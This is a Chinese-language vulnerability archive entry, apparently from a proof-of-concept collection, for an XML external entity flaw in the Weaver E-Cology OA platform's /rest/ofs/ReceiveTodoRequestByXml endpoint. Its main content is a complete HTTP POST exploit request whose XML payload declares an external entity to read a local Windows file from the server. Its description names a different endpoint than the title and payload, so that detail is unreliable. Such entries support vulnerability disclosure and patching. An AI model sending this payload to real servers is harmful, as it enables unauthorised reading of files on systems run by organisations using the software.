---
title: 泛微OA E-Cology /rest/ofs/ReceiveTodoRequestByXml XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: 泛微
product: 泛微OA E-Cology
published: '2026-01-30'
poc: Public
language: http
source: https://gobysec.net/updates#Fanwei
biupoc_url: https://poc.biu.life/ti/tQh06FQ2AxqethJpQIy4djM-W4ajqd52h5EGFOvLtiC_XmVoVHGDrxjqy8_unGrSh9r_35xRp44SMgL95Hg6sHfGp1Xt3k3-C4CwrpTK2GONaEKzHoVczD-t6vgUcLd_DKneKPq0QTZqdvw
references:
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://www.secevery.com/toBugInfo?id=1877617594108526594
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://zhuanlan.zhihu.com/p/643708947
- https://cn-sec.com/archives/1899864.html
- https://cn-sec.com/archives/1874193.html
- https://it.shanghaitech.edu.cn/2023/0714/c8406a1079553/page.htm
- https://www.h3c.com/cn/d_202309/1931106_30003_0.htm
- https://github.com/Asura88/deleteUserRequestInfoByXml
- https://cn-sec.com/archives/3005370.html
---

# 泛微OA E-Cology /rest/ofs/ReceiveTodoRequestByXml XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tQh06FQ2AxqethJpQIy4djM-W4ajqd52h5EGFOvLtiC_XmVoVHGDrxjqy8_unGrSh9r_35xRp44SMgL95Hg6sHfGp1Xt3k3-C4CwrpTK2GONaEKzHoVczD-t6vgUcLd_DKneKPq0QTZqdvw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：泛微OA E-Cology
- **收录日期**：2026-01-30
- **PoC 状态**：Public

## 描述

泛微e-cology是一款由泛微网络科技开发的协同管理平台，支持人力资源、财务、行政等多功能管理和移动办公。泛微e-cology系统接口&nbsp;/rest/ofs/deleteRequestInfoByXml 存在XXE漏洞

## PoC

```http
POST /rest/ofs/ReceiveTodoRequestByXml HTTP/1.1
Host: 
Content-Type: application/xml
Content-Length: 569
User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/71.0.3578.98 Safari/537.36 skyeye-scanner
Cookie: JSESSIONID=1596D16691A3C7B7587E2064A18BC201; ASP.NET_SessionId=phs2t2yisvhzjfbfiqkaprxp; show_vpn=0
Accept-Encoding: gzip

<?xml version='1.0' encoding='UTF-8'?>
<!DOCTYPE foo [
<!ENTITY test SYSTEM "file:///c://Windows//win.ini">
]>
<OtherFlowData>
  <syscode>&test;</syscode>
  <flovid>2</flovid>
  <reauestname>标题名称TEST</reauestname>
  <sworkf1owname>流程类型测试用</sworkf1owname>
  <nodename>节点名称</nodename>
  <pcur1>/test.jsp</pcur1>
  <appurl></appurl>
  <viewtype>1</viewtype>
  <creator>ofs01</creator>
  <createdatetime>2018-01-20 01:43:43</createdatetime>
  <receiver>ofs02</receiver>
  <receivedatetime>2024-01-20 01:43:43</receivedatetime>
</OtherFlowData>
```

独立文件：[`pocs/2026/2026_泛微oa-e-cology-rest-ofs-receivetodorequestbyxml-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_泛微oa-e-cology-rest-ofs-receivetodorequestbyxml-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Fanwei
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://www.secevery.com/toBugInfo?id=1877617594108526594
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://zhuanlan.zhihu.com/p/643708947
- https://cn-sec.com/archives/1899864.html
- https://cn-sec.com/archives/1874193.html
- https://it.shanghaitech.edu.cn/2023/0714/c8406a1079553/page.htm
- https://www.h3c.com/cn/d_202309/1931106_30003_0.htm
- https://github.com/Asura88/deleteUserRequestInfoByXml
- https://cn-sec.com/archives/3005370.html
